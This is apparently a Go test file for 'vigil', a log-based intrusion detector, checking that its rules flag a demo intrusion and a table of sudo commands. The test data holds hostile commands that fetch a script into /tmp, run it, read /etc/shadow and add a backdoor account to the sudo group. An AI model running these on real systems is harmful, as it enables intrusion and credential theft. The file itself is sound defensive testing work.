package rules

import (
	"testing"
	"time"

	"github.com/tylers3666/vigil/internal/agent/parse"
	"github.com/tylers3666/vigil/internal/detect"
	"github.com/tylers3666/vigil/internal/loggen"
	"github.com/tylers3666/vigil/pkg/alert"
	"github.com/tylers3666/vigil/pkg/event"
)

func engine(t *testing.T) *detect.Engine {
	t.Helper()
	rs, err := detect.LoadRules(Builtin)
	if err != nil {
		t.Fatal(err)
	}
	if len(rs) == 0 {
		t.Fatal("no built-in rules loaded")
	}
	eng, err := detect.New(rs)
	if err != nil {
		t.Fatal(err)
	}
	return eng
}

// demoAlerts runs the demo intrusion's auth.log through the real parser and
// every built-in rule.
func demoAlerts(t *testing.T) []alert.Alert {
	t.Helper()
	p, err := parse.New("auth", parse.Context{AgentID: "t", Hostname: "fallback", SourceType: "file"})
	if err != nil {
		t.Fatal(err)
	}
	var events []event.Event
	for _, l := range loggen.New(1).Story(time.Now().Add(-time.Minute)) {
		events = append(events, p.Parse(l.Text))
	}
	return engine(t).Process(events)
}

func byRule(alerts []alert.Alert) map[string][]alert.Alert {
	m := map[string][]alert.Alert{}
	for _, a := range alerts {
		m[a.Rule.ID] = append(m[a.Rule.ID], a)
	}
	return m
}

func TestDemoBackdoorAccountIsDetected(t *testing.T) {
	got := byRule(demoAlerts(t))["vigil-user-created"]
	if len(got) != 1 {
		t.Fatalf("want 1 user-created alert from the demo, got %d", len(got))
	}
	a := got[0]
	if a.User != "sysupdate" || a.Host != loggen.Hostname || a.Title != "User sysupdate created on web-prod-01" {
		t.Fatalf("unexpected alert: %+v", a)
	}
}

func TestWindowsUserCreationIsDetected(t *testing.T) {
	// The shape the winlog mapper gives event 4720.
	e := event.New(time.Now().Add(-time.Minute))
	e.Source = event.Source{Agent: "t", Type: "wineventlog", Name: "Security"}
	e.Category, e.Action, e.Outcome, e.Severity = event.CategoryAuth, "user_create", event.OutcomeSuccess, 4
	e.Host.Name = "win-01"
	e.User = &event.User{Name: "helpdesk2", Domain: "CORP"}
	got := byRule(engine(t).Process([]event.Event{e}))["vigil-user-created"]
	if len(got) != 1 || got[0].Title != "User helpdesk2 created on win-01" {
		t.Fatalf("want one alert for helpdesk2, got %+v", got)
	}
}

// sudoEvent is what the auth parser makes of a successful sudo line.
func sudoEvent(cmd string) event.Event {
	e := event.New(time.Now().Add(-time.Minute))
	e.Source = event.Source{Agent: "t", Type: "file", Name: "/var/log/auth.log"}
	e.Category, e.Action, e.Outcome, e.Severity = event.CategoryProcess, "privilege_escalation", event.OutcomeSuccess, 2
	e.Host.Name = "web-prod-01"
	e.User = &event.User{Name: "deploy"}
	e.Process = &event.Process{Name: "sudo", CommandLine: cmd}
	return e
}

func TestSudoRules(t *testing.T) {
	cases := []struct {
		cmd  string
		want string // rule ID, or "" for no alert
	}{
		{"/usr/bin/curl -fsSL http://198.51.100.23/x.sh -o /tmp/.x.sh", "vigil-sudo-download"},
		{"/usr/bin/wget -q http://198.51.100.23/x.sh", "vigil-sudo-download"},
		{"curl http://example.com/a", "vigil-sudo-download"},
		{"/usr/bin/apt install curl wget", ""},
		{"/bin/bash /tmp/.x.sh", "vigil-sudo-run-from-tmp"},
		{"/bin/sh -c /dev/shm/run", "vigil-sudo-run-from-tmp"},
		{"/tmp/payload", "vigil-sudo-run-from-tmp"},
		{"/var/tmp/.hidden/kworker --daemon", "vigil-sudo-run-from-tmp"},
		{"/usr/bin/rm -rf /tmp/build", ""},
		{"/usr/bin/cat /etc/shadow", "vigil-sudo-shadow-read"},
		{"/usr/bin/cp /etc/gshadow /home/deploy/g", "vigil-sudo-shadow-read"},
		{"/usr/bin/vim /etc/shadow.bak", ""},
		{"/usr/sbin/usermod -aG sudo sysupdate", "vigil-sudo-admin-group"},
		{"/usr/bin/gpasswd -a bob wheel", "vigil-sudo-admin-group"},
		{"/usr/sbin/adduser bob sudo", "vigil-sudo-admin-group"},
		{"/usr/sbin/usermod -aG docker bob", ""},
		{"/usr/sbin/usermod -l sudoer2 sudoer", ""},
		{"/usr/bin/apt upgrade -y", ""},
		{"/usr/bin/systemctl restart nginx", ""},
	}
	eng := engine(t)
	for _, tc := range cases {
		alerts := eng.Process([]event.Event{sudoEvent(tc.cmd)})
		var got []string
		for _, a := range alerts {
			got = append(got, a.Rule.ID)
		}
		switch {
		case tc.want == "" && len(got) != 0:
			t.Errorf("%q: want no alert, got %v", tc.cmd, got)
		case tc.want != "" && (len(got) != 1 || got[0] != tc.want):
			t.Errorf("%q: want only %s, got %v", tc.cmd, tc.want, got)
		}
	}
}

func TestDemoSudoAbuseIsDetected(t *testing.T) {
	alerts := byRule(demoAlerts(t))
	for _, id := range []string{"vigil-sudo-download", "vigil-sudo-run-from-tmp", "vigil-sudo-shadow-read", "vigil-sudo-admin-group"} {
		got := alerts[id]
		if len(got) != 1 {
			t.Errorf("%s: want 1 alert from the demo, got %d", id, len(got))
			continue
		}
		if got[0].User != "deploy" {
			t.Errorf("%s: alert is for %q, want the attacker's deploy account", id, got[0].User)
		}
	}
}

func TestDemoAdminWorkRaisesNoAlerts(t *testing.T) {
	for _, a := range demoAlerts(t) {
		if a.User == "tyler" {
			t.Errorf("normal admin work raised %s: %s", a.Rule.ID, a.Title)
		}
	}
}
